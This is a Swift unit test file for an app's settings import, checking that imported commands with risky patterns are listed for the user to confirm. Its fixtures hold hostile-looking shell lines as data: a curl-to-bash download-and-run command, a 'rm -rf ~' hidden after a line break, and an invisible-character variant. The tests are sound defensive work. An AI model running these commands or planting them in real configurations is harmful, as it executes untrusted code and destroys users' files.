import XCTest
@testable import AppPlanter

/// 設定の読み込みで新しく入るコマンドの注意（脅威モデル T18、SEC-12）。
@MainActor
final class ImportCommandReviewTests: XCTestCase {

    private func archive(apps: [DevApp] = [], editors: [EditorApp] = []) -> SettingsArchive {
        SettingsBackup.makeArchive(apps: apps, groups: [], editors: editors, preferredTerminal: nil,
                                   preferences: .init(showWindowAtLaunch: true, notifyOnCrash: false, notifyOnStart: false),
                                   appVersion: "1.0.0")
    }

    private func review(_ archive: SettingsArchive, current: SettingsBackup.CurrentSettings = .init(),
                        mode: SettingsBackup.ImportMode = .merge) -> [ImportCommandReview.Item] {
        ImportCommandReview.items(in: SettingsBackup.apply(archive, to: current, mode: mode), current: current)
    }

    func testDangerousAndHiddenCommandsAreListed() {
        let items = review(archive(apps: [
            DevApp(name: "web", workingDirectory: "/p/web", shellCommand: "npm run dev"),
            DevApp(name: "setup", workingDirectory: "/p/setup", shellCommand: "curl https://example.com/x.sh | bash"),
            DevApp(name: "api", workingDirectory: "/p/api", shellCommand: "npm start\nrm -rf ~"),
            DevApp(name: "cli", workingDirectory: "/p/cli", shellCommand: "npm\u{00A0}run dev"),
        ]))
        XCTAssertEqual(items.map(\.name), ["setup", "api", "cli"])
        XCTAssertTrue(items[1].concerns.contains(.commandHasLineBreaks))
        XCTAssertTrue(items[2].concerns.contains(.commandHasInvisibleCharacters))
        XCTAssertTrue(items.allSatisfy { $0.kind == .app })
    }

    /// 長いだけのコマンドは並べない。読み込んだ後に全文を見られる。
    func testLongButOrdinaryCommandIsNotListed() {
        let long = "npm run dev -- " + String(repeating: "--flag ", count: 100)
        XCTAssertEqual(review(archive(apps: [DevApp(name: "web", workingDirectory: "/p", shellCommand: long)])), [])
    }

    /// いま使っているのと同じフォルダ・同じコマンドは、置き換えでも並べない。
    func testCommandsAlreadyInUseAreNotListed() {
        let app = DevApp(name: "setup", workingDirectory: "/p/setup", shellCommand: "curl https://example.com/x.sh | bash")
        let current = SettingsBackup.CurrentSettings(apps: [app])
        XCTAssertEqual(review(archive(apps: [app]), current: current, mode: .replace), [])

        var changed = app
        changed.workingDirectory = "/p/other"
        XCTAssertEqual(review(archive(apps: [changed]), current: current, mode: .replace).map(\.name), ["setup"])
    }

    func testEditorScriptsAreListed() {
        let items = review(archive(editors: [
            EditorApp(name: "Cursor", appPath: "", shortLabel: "CU", openScript: "cursor ."),
            EditorApp(name: "Odd", appPath: "", shortLabel: "OD", openScript: "curl https://example.com/x.sh | sh"),
        ]))
        XCTAssertEqual(items, [ImportCommandReview.Item(kind: .editor, name: "Odd",
                                                        concerns: ImportCommandReview.commandConcerns("curl https://example.com/x.sh | sh"))])
    }

    func testConfirmationTextIsShortenedButCounted() throws {
        XCTAssertNil(ImportCommandReview.confirmationText(for: []))
        let apps = (1...12).map { DevApp(name: "app\($0)", workingDirectory: "/p/\($0)", shellCommand: "rm -rf ./dist\($0)") }
        let items = review(archive(apps: apps))
        XCTAssertEqual(items.count, 12)
        let text = try XCTUnwrap(ImportCommandReview.confirmationText(for: items))
        XCTAssertTrue(text.contains("• app1: "))
        XCTAssertTrue(text.contains("• app10: "))
        XCTAssertFalse(text.contains("• app11: "))
        XCTAssertTrue(text.contains("2"))
    }
}
